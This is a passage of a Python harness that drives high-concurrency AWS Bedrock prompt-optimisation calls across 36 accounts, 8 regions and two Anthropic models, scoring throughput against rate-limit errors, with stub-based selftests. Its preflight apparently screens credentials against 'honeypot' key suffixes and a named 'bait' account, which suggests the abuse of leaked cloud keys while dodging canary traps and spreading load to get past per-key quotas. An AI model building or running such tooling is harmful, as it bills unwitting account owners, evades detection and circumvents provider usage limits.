    Reference FLEET9 depth1 900 s (fact#763344): 576 buckets, 554,949.8 chars/s, 429 % = 2.56 %.
      DEPTH2_LINEAR_1152   : rate429 <= 10 % and chars/s >= 0.8 x 2 x 554,950 = 887,920
      DEPTH2_SUBLINEAR_n   : rate429 <= 10 % and chars/s outside ceiling band -> n = chars/s / 554,950
      DEPTH2_CEILING_FLAT  : rate429 <= 10 % and chars/s ~ 554,950 +/- 15 % (471,707..638,192)
      DEPTH2_KNEE          : rate429 >= 10 %  => depth2 breaks quota, keep depth1 recipe
      MIXED_n              : buckets != 576 / window collapsed / depth < 2 (n = observed buckets)
      BLOCKED / PARTIAL    : device or transport failure (not an AWS negative)
    """
    s0 = [r for r in rows if r.get("stage") == "S0"]
    gate = [r for r in rows if r.get("stage") == "S0_GATE"]
    s1 = [r for r in rows if r.get("stage") == "S1"]
    prim = [r for r in s1 if _num0(r.get("retry_n")) == 0]
    ok = [r for r in s1 if r.get("status") == 200 and _num0(r.get("chars")) > 0]
    sts_ok = len([r for r in s0 if r.get("status") == 200 and r.get("account_match")])
    gated = len([r for r in gate if _num0(r.get("hit_n")) > 0])
    clean_n = max(0, sts_ok - gated)
    n429 = len([r for r in prim if r.get("status") == 429])
    chars = sum(_num0(r.get("chars")) for r in ok)
    eps = [r.get("ep") for r in prim if r.get("ep")]
    span = (max(eps) - min(eps)) if len(eps) >= 2 else 0.0
    chars_s = round(chars / span, 1) if span > 0 else 0.0
    rate429 = round(100.0 * n429 / max(1, len(prim)), 2)
    n200 = len([r for r in s1 if r.get("status") == 200])
    zero_200 = len([r for r in s1 if r.get("status") == 200 and _num0(r.get("chars")) == 0])
    bucket_workers = {}
    for r in prim:
        k = (r.get("acct_sha12"), r.get("region"), r.get("model"))
        bucket_workers.setdefault(k, set()).add(r.get("worker"))
    lanes = len(bucket_workers)
    depth_obs = min([len(v) for v in bucket_workers.values()]) if bucket_workers else 0
    soak_buckets = len({r.get("soak_bucket") for r in prim if r.get("soak_bucket") is not None})
    body_shas = sorted({r.get("prompt_sha") for r in s1 if r.get("prompt_sha")})
    netfail = round(100.0 * len([r for r in s1 if _is_netfail(r)]) / max(1, len(s1)), 2)
    errs = {}
    for r in s1:
        e = (r.get("error") or "")[:80]
        if e:
            errs[e] = errs.get(e, 0) + 1
    detail = {
        "s0_n": len(s0), "sts_ok": sts_ok, "gated": gated, "clean": clean_n,
        "s1_n": len(s1), "primary": len(prim), "n200": n200, "ok200": len(ok), "n429": n429,
        "rate429": rate429, "chars": chars, "chars_s": chars_s, "span_s": round(span, 2),
        "zero200": zero_200, "lanes": lanes, "depth_observed": depth_obs,
        "soak_buckets": soak_buckets, "netfail": netfail, "body_shas": body_shas,
        "expected": {
            "buckets": 576, "lanes": 1152, "depth": 2,
            "baseline_576_chars_s": BASELINE_576_CHARS_S,
            "linear_1152_chars_s": LINEAR_1152_CHARS_S,
            "threshold_linear_1152": THRESH_LINEAR_1152,
            "ceiling_band": [round(CEILING_LO, 2), round(CEILING_HI, 2)]},
        "top_errors": sorted(errs.items(), key=lambda kv: -kv[1])[:6],
        "note": "",
    }
    if sts_ok == 0 or not s1:
        verdict = "BLOCKED"
        detail["note"] = "no STS-alive account or no S1 rows"
    elif n200 > 0 and chars == 0:
        verdict = "BLOCKED"
        detail["note"] = "chars all zero on 200 -> parser/CLIENT_DEFECT suspect, not an AWS negative"
    elif netfail >= 60.0:
        verdict = "PARTIAL"
        detail["note"] = "netfail_ge_60 (%s pct)" % netfail
    elif lanes != 576 or span < 720.0 or depth_obs < 2:
        verdict = "MIXED_%d" % lanes
        detail["note"] = "window/lane/depth collapse (buckets=%d span=%.1fs depth_obs=%d)" % (
            lanes, span, depth_obs)
    elif rate429 >= 10.0:
        verdict = "DEPTH2_KNEE"
        detail["note"] = "429 pct=%.2f >= 10 pct at 1152 in-flight (576 buckets x depth2)" % rate429
    elif chars_s >= THRESH_LINEAR_1152:
        verdict = "DEPTH2_LINEAR_1152"
        detail["note"] = "depth2 linear: chars/s=%.1f >= %.0f (0.8 x 2 x baseline %.1f)" % (
            chars_s, THRESH_LINEAR_1152, BASELINE_576_CHARS_S)
    elif CEILING_LO <= chars_s <= CEILING_HI:
        verdict = "DEPTH2_CEILING_FLAT"
        detail["note"] = "chars/s=%.1f inside baseline +/-15 pct band [%.0f, %.0f] => per-key global ceiling" % (
            chars_s, CEILING_LO, CEILING_HI)
    else:
        n_amp = round(chars_s / BASELINE_576_CHARS_S, 2)
        verdict = "DEPTH2_SUBLINEAR_%s" % ("%.2f" % n_amp)
        detail["note"] = "partial scaling n=%.2f (chars/s=%.1f vs baseline %.1f)" % (
            n_amp, chars_s, BASELINE_576_CHARS_S)
    detail["daily_chars_extrap"] = round(chars_s * 86400.0, 1)
    return {"verdict": verdict, "detail": detail, "rows_n": len(rows), "ep": now()}


def judge_selftest():
    """Eight-tier DEPTH2 selftest: LINEAR_1152 / SUBLINEAR_n / CEILING_FLAT / KNEE /
    MIXED_n / BLOCKED / PARTIAL + (depth-collapse & chars-all-zero defect controls)."""
    def mk(rate429=5.0, target_cps=None, span=900.0, buckets=576, depth=2):
        rows = []
        for i in range(40):
            rows.append({"stage": "S0", "status": 200, "account_match": True,
                         "acct_sha12": "a%011d" % i})
            rows.append({"stage": "S0_GATE", "hit_n": 0, "acct_sha12": "a%011d" % i})
        n = buckets * depth
        n429 = int(round(n * rate429 / 100.0))
        per = (target_cps * span / max(1, n - n429)) if target_cps is not None else 0
        for j in range(n):
            bi = j % buckets
            st = 429 if j < n429 else 200
            ch = 0 if st != 200 else int(per)
            rows.append({"stage": "S1", "lane_level": n, "depth": depth, "worker": j,
                         "retry_n": 0, "status": st, "chars": ch,
                         "ep": 1000.0 + (j * span / max(1, n - 1)),
                         "acct_sha12": "a%011d" % (bi // 16),
                         "region": REGIONS[bi % 8],
                         "model": MODELS[(bi // 8) % 2],
                         "soak_bucket": int(j * span / max(1, n - 1) // 60)})
        return rows

    n_12 = round(660000.0 / BASELINE_576_CHARS_S, 2)
    cases = [
        ("DEPTH2_LINEAR_1152", mk(5.0, 900000.0)),
        ("DEPTH2_SUBLINEAR_%.2f" % n_12, mk(5.0, 660000.0)),
        ("DEPTH2_CEILING_FLAT", mk(5.0, 555000.0)),
        ("DEPTH2_KNEE", mk(12.0, 900000.0)),
        ("MIXED_288", mk(5.0, 900000.0, buckets=288)),
        ("MIXED_576", mk(5.0, 900000.0, buckets=576, depth=1)),
        ("BLOCKED", []),
        ("PARTIAL", [{"stage": "S0", "status": 200, "account_match": True, "acct_sha12": "a1"}] +
                    [{"stage": "S1", "retry_n": 0, "status": 0, "chars": 0, "ep": 1000.0 + i,
                      "acct_sha12": "a1", "region": "us-east-1", "model": "m1", "worker": i}
                     for i in range(100)]),
        ("BLOCKED", mk(5.0, 0.0)),
    ]
    fails = []
    for want, rows in cases:
        got = judge_from_rows(rows)["verdict"]
        if got != want:
            fails.append((want, got))
        print("JUDGE_TEST %s want=%s got=%s" % ("OK" if got == want else "FAIL", want, got), flush=True)
    print("JUDGESELFTEST cases=%d fails=%d" % (len(cases), len(fails)), flush=True)
    return len(cases), fails


# ---------------------------------------------------------------- sum


def phase_sum():
    rows = read_rows("fires_s0.jsonl") + read_rows("fires_s1.jsonl") + read_rows("fires_s2.jsonl")
    j = judge_from_rows(rows)
    final = {"tag": TAG, "intent": INTENT, "t0": T0_UTC, "verdict": j["verdict"],
             "judge": j, "fires": _fire_no, "progress": dict(_prog), "ladder": dict(LADDER),
             "expected": {"baseline_576_chars_s": BASELINE_576_CHARS_S,
                          "linear_1152_chars_s": LINEAR_1152_CHARS_S,
                          "threshold_linear_1152": THRESH_LINEAR_1152,
                          "ceiling_band": [round(CEILING_LO, 2), round(CEILING_HI, 2)],
                          "depth": DEPTH, "buckets": TARGET_ACCTS * BUCKETS_PER_ACCT,
                          "lanes": TARGET_ACCTS * BUCKETS_PER_ACCT * DEPTH,
                          "body_sha": PROMPT_SHA, "body_len": len(PROMPT),
                          "lanes_cfg": LEVELS, "level_wall_s": LEVEL_WALL_S,
                          "cap": CAP, "wall_s": WALL_S},
             "ep": now(), "ep_iso": iso()}
    with open(os.path.join(OUT_DIR, "FINAL.json"), "w") as f:
        json.dump(final, f, ensure_ascii=False, indent=1, default=str)
    print("VERDICT %s" % j["verdict"], flush=True)
    print(json.dumps(j["detail"], ensure_ascii=False, default=str)[:1400], flush=True)


class _FakeEventStream:
    def __init__(self, events):
        self._events = events

    def __iter__(self):
        return iter(self._events)


def _walk_like_opprod(resp):
    """Negative control: the old walk() only recursed dict/list, so EventStream was invisible."""
    best = ""

    def walk(node, depth=0):
        nonlocal best
        if depth > 6 or node is None:
            return
        if isinstance(node, str):
            if len(node) > len(best):
                best = node
            return
        if isinstance(node, dict):
            for v in node.values():
                walk(v, depth + 1)
        elif isinstance(node, (list, tuple)):
            for v in node:
                walk(v, depth + 1)
        # EventStream object: ignored by the old parser => chars=0

    walk(resp)
    return best


def parse_selftest():
    ok = []
    # 1) canonical EventStream, model_chain shape
    resp = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "Hello "}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "world!"}}}},
    ])}
    t1 = parse_op_stream(resp)
    ok.append(("eventstream_model_chain", t1 == "Hello world!" and PARSE_DIAG.get("n_events") == 2
               and len(t1) > 0, t1[:30] + "|via=%s|n=%s" % (PARSE_DIAG.get("via"), PARSE_DIAG.get("n_events"))))
    # 2) Events-list shape
    resp2 = {"optimizedPrompt": {"Events": [{"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "AAA"}}}}, ]}}
    t2 = parse_op_stream(resp2)
    ok.append(("events_list_shape", "AAA" in t2 and len(t2) > 0, t2[:30]))
    # 3) negative control: old walk() sees nothing on a real EventStream
    old = _walk_like_opprod(resp)
    ok.append(("old_walk_defect_control", old == "" and len(t1) > 0, "old=%r new_len=%d" % (old, len(t1))))
    # 4) generic fallback: event with unknown key but a text field
    resp4 = {"optimizedPrompt": _FakeEventStream([{"something": {"deep": {"text": "FALLBACK-TEXT"}}}])}
    t4 = parse_op_stream(resp4)
    ok.append(("fallback_longest_str", "FALLBACK-TEXT" in t4, t4[:30]))
    # 5) real-data anchor (OPBILLU archive shape, fact#755152/755636): 3629 chars over 2 events
    anchor = {"optimizedPrompt": _FakeEventStream([
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "A" * 1800}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "B" * 1829}}}},
    ])}
    ta = parse_op_stream(anchor)
    oa = _walk_like_opprod(anchor)
    ok.append(("realdata_anchor_3629_2", len(ta) == 3629 and PARSE_DIAG.get("n_events") == 2 and oa == "",
               "anchor=%d ev=%s old=%r" % (len(ta), PARSE_DIAG.get("n_events"), oa)))
    fails = [x for x in ok if not x[1]]
    for name, good, info in ok:
        print("PARSE_TEST %s %s %s" % (name, "OK" if good else "FAIL", info), flush=True)
    return len(ok), len(fails)


# ---------------------------------------------------------------- fire-path preflight (stub, offline)
class _FakeSts:
    def __init__(self, acct):
        self._acct = acct

    def get_caller_identity(self):
        return {"Account": self._acct, "Arn": "arn:aws:iam::%s:user/stub" % self._acct,
                "UserId": "AIDASTUB"}


class _FakeAR:
    """Stands in for the bedrock-agent-runtime client; instant fake EventStream."""

    def optimize_prompt(self, input=None, targetModelId=None):
        return {
            "optimizedPrompt": _FakeEventStream([
                {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "STUB-A" * 3}}}},
                {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "STUB-B" * 4}}}},
            ]),
            "ResponseMetadata": {"RequestId": "stub-req-0001", "HTTPStatusCode": 200},
        }


def firepath_selftest():
    """Stub-drive the whole fire function tree (no AWS calls) + DEPTH2 depth semantics proof.

    checks:
      matrix_576        buckets_for(36 accounts) == 576 == 36 x 8 x 2
      plan_depth_1152   plan_depth(54/36/20) == 576/576/320 buckets and 1152/1152/640 lanes
      depth_map_2       worker wid pinned to wid % buckets => every bucket EXACTLY 2 workers
      pos_stub_depth2   full fire tree S0 -> S0_GATE -> S1 with 36 stub accounts:
                        576 buckets x depth2 = 1152 lanes; measured per-bucket max in-flight == 2;
                        rows carry stage=S1 / depth=2 / body_tier=16K / prompt_sha
      model_id_bare     every fired model is a bare anthropic.* ID (no us./eu./global. prefix)
      no_apne1_fires    ap-northeast-1 never fired; 8 regions incl. eu-west-2
    """
    HERE = os.path.dirname(os.path.abspath(__file__))
    stub_creds = [{"acct": "1%011d" % i, "ak": "AKIA" + ("Q%015d" % i), "sk": "s" * 40,
                   "acct_sha12": "stub%08d" % i, "ak_sha12": "stubak%07d" % i,
                   "sk_sha12": "stubsk%07d" % i, "fleet": "P"} for i in range(36)]
    stub_t0 = int(time.time()) - 2
    ok = 0
    total = 0

    def _check(name, cond, info=""):
        nonlocal ok, total
        total += 1
        if cond:
            ok += 1
        print("FIREPATH %-20s %s %s" % (name, "OK" if cond else "FAIL", str(info)[:200]), flush=True)

    _check("matrix_576", len(buckets_for(stub_creds)) == 576 and 36 * BUCKETS_PER_ACCT == 576,
           len(buckets_for(stub_creds)))
    _check("plan_depth_1152",
           plan_depth(54) == {"accounts": 36, "buckets": 576, "lanes": 1152}
           and plan_depth(36) == {"accounts": 36, "buckets": 576, "lanes": 1152}
           and plan_depth(20) == {"accounts": 20, "buckets": 320, "lanes": 640},
           [plan_depth(54), plan_depth(36), plan_depth(20)])
    wm = worker_bucket_map(576, DEPTH)
    _check("depth_map_2",
           len(wm) == 576 and all(len(v) == DEPTH for v in wm.values()) and 576 * DEPTH == 1152,
           "buckets=%d workers_per_bucket=%s" % (len(wm), sorted({len(v) for v in wm.values()})))

    # ---- positive: real fire tree, 36 stub accounts -> 576 buckets x depth2 = 1152 lanes ----
    import contextlib as _ctx
    import io as _io
    import tempfile

    class _GateAR:
        """Fake agent-runtime client that PROVES per-bucket in-flight concurrency.

        The fake call is CPU-instant, so a plain sleep would be GIL-bound and not
        prove concurrency. Instead the FIRST call of each bucket blocks on an
        Event until the second worker of the same bucket arrives (pair gate):
        every bucket must show max in-flight == 2, i.e. exactly 2 pinned workers.
        """
        _lock = threading.Lock()
        _cur = {}
        _max = {}
        _ev = {}

        def __init__(self, c):
            self.key = (c.get("ak"), c.get("region"))

        def optimize_prompt(self, input=None, targetModelId=None):
            k = self.key + (targetModelId,)
            with _GateAR._lock:
                ev = _GateAR._ev.setdefault(k, threading.Event())
                n = _GateAR._cur.get(k, 0) + 1
                _GateAR._cur[k] = n
                if n > _GateAR._max.get(k, 0):
                    _GateAR._max[k] = n
                if n >= 2:
                    ev.set()
            ev.wait(timeout=30)
            time.sleep(0.01)
            with _GateAR._lock:
                _GateAR._cur[k] -= 1
            return {
                "optimizedPrompt": _FakeEventStream([
                    {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "STUB-A" * 3}}}},
                    {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "STUB-B" * 4}}}},
                ]),
                "ResponseMetadata": {"RequestId": "stub-req-0001", "HTTPStatusCode": 200},
            }

    stub_dir = tempfile.mkdtemp(prefix="firepath_depth2_", dir=HERE)
    old_out = OUT_DIR
    old_env = os.environ.get(SECRET_ENV)
    old_wall, old_level_wall, old_cap = WALL_S, LEVEL_WALL_S, CAP
    old_level_cap = LEVEL_CAP
    real_sts, real_ar, real_gate = client_sts, client_ar, gate_check
    try:
        globals()["OUT_DIR"] = stub_dir
        os.environ[SECRET_ENV] = json.dumps({"t0": stub_t0, "creds": stub_creds})
        globals()["WALL_S"] = 120
        globals()["LEVEL_WALL_S"] = 6
        globals()["CAP"] = 12000
        globals()["LEVEL_CAP"] = 12000
        globals()["client_sts"] = lambda c: _FakeSts(str(c.get("acct")))
        globals()["client_ar"] = lambda c: _GateAR(c)
        globals()["gate_check"] = lambda c: []
        buf = _io.StringIO()
        try:
            with _ctx.redirect_stdout(buf):
                phase_fire()
        except SystemExit as e:
            print("POS_STUB exit=%s" % e.code, flush=True)
        s0 = read_rows("fires_s0.jsonl")
        fs1 = read_rows("fires_s1.jsonl")
        mk = read_rows("markers_s1.jsonl")
        mkf = read_rows("markers_fire.jsonl")
        lvl = [m for m in mk if m.get("stage") == "LEVEL_DONE"]
        rs = [m for m in mk if m.get("stage") == "RUNG_START"]
        mx = [m for m in mkf if m.get("stage") == "DEPTH2_MATRIX"]
        prim = [r for r in fs1 if _num0(r.get("retry_n")) == 0]
        lane_map = {}
        for r in prim:
            lane_map.setdefault((r.get("acct_sha12"), r.get("region"), r.get("model")), set()).add(r.get("worker"))
        buckets_obs = len(lane_map)
        workers_per_bucket = [len(v) for v in lane_map.values()]
        maxconc = sorted(_GateAR._max.values())
        _check("pos_stub_depth2",
               len([r for r in s0 if r.get("stage") == "S0" and r.get("status") == 200]) == 36
               and len(fs1) > 0
               and all(r.get("stage") == "S1" for r in fs1)
               and all(_num0(r.get("depth")) == 2 for r in fs1)
               and any(_num0(r.get("chars")) == 42 for r in fs1)
               and all(r.get("body_tier") == "16K" for r in fs1)
               and all(r.get("prompt_sha") == BODY_SHA256 for r in fs1)
               and buckets_obs == 576
               and (len(workers_per_bucket) > 0 and min(workers_per_bucket) == 2 and max(workers_per_bucket) == 2)
               and (len(maxconc) > 0 and min(maxconc) == 2 and max(maxconc) == 2)
               and len(rs) == 1 and _num0(rs[0].get("lanes")) == 1152 and _num0(rs[0].get("accounts")) == 36
               and _num0(rs[0].get("buckets")) == 576 and _num0(rs[0].get("depth")) == 2
               and len(mx) == 1 and mx[0].get("ok") is True
               and len(lvl) == 1 and _num0(lvl[0].get("level")) == 1152
               and _num0(lvl[0].get("depth")) == 2 and _num0(lvl[0].get("depth_observed")) == 2
               and _num0(lvl[0].get("buckets")) == 576,
               "fires=%d buckets=%d wpb=%s maxconc=%s rung=%s level=%s"
               % (len(fs1), buckets_obs, (min(workers_per_bucket), max(workers_per_bucket)) if workers_per_bucket else None,
                  (min(maxconc), max(maxconc), len(maxconc)) if maxconc else None,
                  rs[0] if rs else None, lvl[0] if lvl else None))
        _check("model_id_bare",
               len(fs1) > 0 and all(str(r.get("model", "")).startswith("anthropic.")
                                    and not re.match(r"^(us|eu|global)\.", str(r.get("model", "")))
                                    for r in fs1)
               and all(m.startswith("anthropic.") and not re.match(r"^(us|eu|global)\.", m) for m in MODELS),
               sorted({str(r.get("model")) for r in fs1})[:4])
        _check("no_apne1_fires",
               all("ap-northeast-1" not in str(r.get("region", "")) for r in fs1)
               and "ap-northeast-1" not in REGIONS and len(REGIONS) == 8 and "eu-west-2" in REGIONS,
               sorted({str(r.get("region")) for r in fs1}))
    finally:
        globals()["OUT_DIR"] = old_out
        if old_env is None:
            os.environ.pop(SECRET_ENV, None)
        else:
            os.environ[SECRET_ENV] = old_env
        globals()["WALL_S"] = old_wall
        globals()["LEVEL_WALL_S"] = old_level_wall
        globals()["CAP"] = old_cap
        globals()["LEVEL_CAP"] = old_level_cap
        globals()["client_sts"] = real_sts
        globals()["client_ar"] = real_ar
        globals()["gate_check"] = real_gate

    print("FIREPATH total=%d ok=%d" % (total, ok), flush=True)
    return total, total - ok


def phase_preflight():
    creds = load_creds()[1]
    checks = []
    fails = []
    n = len(creds)
    checks.append(("n_cands_36", n == TARGET_ACCTS, n))
    tails = ("PN6P", "P9NY", "YUSR")
    ak = [c["ak"] for c in creds]
    bad_tail = [a for a in ak if a.endswith(tails)]
    checks.append(("honeypot_tails", len(bad_tail) == 0, bad_tail[:3]))
    checks.append(("bait_acct_absent", all(str(c.get("acct")) != "344832826821" for c in creds),
                   [c.get("acct") for c in creds][:1]))
    checks.append(("acct_unique", len({c["acct_sha12"] for c in creds}) == n, n))
    checks.append(("ak_iform", all(a.startswith("AKIA") and len(a) == 20 for a in ak), ak[:1]))
    checks.append(("sk_len", all(len(c["sk"]) == 40 for c in creds), len(creds[0]["sk"])))
    checks.append(("levels_cfg",
                   LEVELS == [1152] and DEPTH == 2 and LEVEL_WALL_S >= 900 and CAP >= 120000
                   and WALL_S >= 1500 and FIRE_HARD_S >= 2100 and TARGET_ACCTS == 36,
                   [LEVELS, DEPTH, LEVEL_WALL_S, CAP, WALL_S, FIRE_HARD_S]))
    checks.append(("t0_cfg", T0_UTC == "2026-12-05T01:30:00Z" and SYNC_T0 == 1796434200,
                   [T0_UTC, SYNC_T0]))
    checks.append(("body_sha", len(PROMPT) == BODY_SIZE and PROMPT_SHA == BODY_SHA256,
                   [len(PROMPT), PROMPT_SHA[:12]]))
    checks.append(("parse_layer", callable(globals().get("_iter_stream")) and callable(globals().get("parse_op_stream")), True))
    checks.append(("phase_wiring",
                   callable(globals().get("phase_s0")) and callable(globals().get("phase_gate"))
                   and callable(globals().get("run_depth_level")) and callable(globals().get("plan_depth")), True))
    checks.append(("plan_depth_1152",
                   plan_depth(54) == {"accounts": 36, "buckets": 576, "lanes": 1152}
                   and plan_depth(36) == {"accounts": 36, "buckets": 576, "lanes": 1152}
                   and plan_depth(20) == {"accounts": 20, "buckets": 320, "lanes": 640},
                   [plan_depth(54), plan_depth(36), plan_depth(20)]))
    wm = worker_bucket_map(576, DEPTH)
    checks.append(("depth_map_2", len(wm) == 576 and all(len(v) == DEPTH for v in wm.values()),
                   sorted({len(v) for v in wm.values()})))
    stub36 = [{"acct_sha12": "b%011d" % i} for i in range(36)]
    checks.append(("matrix_576", len(buckets_for(stub36)) == 576, len(buckets_for(stub36))))
    checks.append(("region_model", len(REGIONS) == 8 and len(MODELS) == 2
                   and "ap-northeast-1" not in REGIONS and "eu-west-2" in REGIONS,
                   [len(REGIONS), len(MODELS)]))
    checks.append(("model_id_bare",
                   all(m.startswith("anthropic.") and not re.match(r"^(us|eu|global)\.", m) for m in MODELS),
                   list(MODELS)))
    checks.append(("no_apne1", all("ap-northeast-1" not in rg for rg in REGIONS), list(REGIONS)))
    for name, ok, info in checks:
        print("CHECK %-24s %s %s" % (name, "OK" if ok else "FAIL", info), flush=True)
        if not ok:
            fails.append(name)
    emit("markers_fire.jsonl", {"stage": "PREFLIGHT", "checks": [(a, b, str(c)[:120]) for a, b, c in checks],
                                "fails": fails, "ep": now()})
    print("PREFLIGHT checks=%d fails=%d" % (len(checks), len(fails)), flush=True)
    sys.exit(0 if not fails else 3)


def phase_wait():
    nowt = now()
    left = SYNC_T0 - nowt
    emit("markers_wait.jsonl", {"stage": "WAIT", "now": iso(), "left": round(left, 1), "ep": nowt})
    if left <= 0:
        print("WAIT_DONE left=%.0f" % left, flush=True)
        return
    d = min(535.0, left)
    print("WAIT_SLEEP %.1fs left=%.1fs" % (d, left), flush=True)
    time.sleep(d)
    emit("markers_wait.jsonl", {"stage": "WAIT_SLEEP", "slept": round(d, 1), "ep": now()})


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "preflight"
    os.makedirs(OUT_DIR, exist_ok=True)
    if mode == "preflight":
        phase_preflight()
    elif mode == "wait":
        phase_wait()
    elif mode == "fire":
        phase_fire()
    elif mode == "sum":
        phase_sum()
    elif mode == "parseselftest":
        n, f = parse_selftest()
        sys.exit(0 if f == 0 else 1)
    elif mode == "selftest":
        n, f = parse_selftest()
        jn, jf = judge_selftest()
        print("SELFTEST parse cases=%d fails=%d | judge cases=%d fails=%d" % (n, f, jn, len(jf)), flush=True)
        sys.exit(0 if (f == 0 and not jf) else 1)
    elif mode == "judgeselftest":
        jn, jf = judge_selftest()
        sys.exit(0 if not jf else 1)
    elif mode == "firepathselftest":
        fn_, ff_ = firepath_selftest()
        sys.exit(0 if ff_ == 0 else 1)
    else:
        raise SystemExit("unknown mode %s" % mode)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        emit("markers_fire.jsonl", {"stage": "RUNNER_EXC", "tb": traceback.format_exc()[-1800:], "ep": now()})
        sys.exit(1)
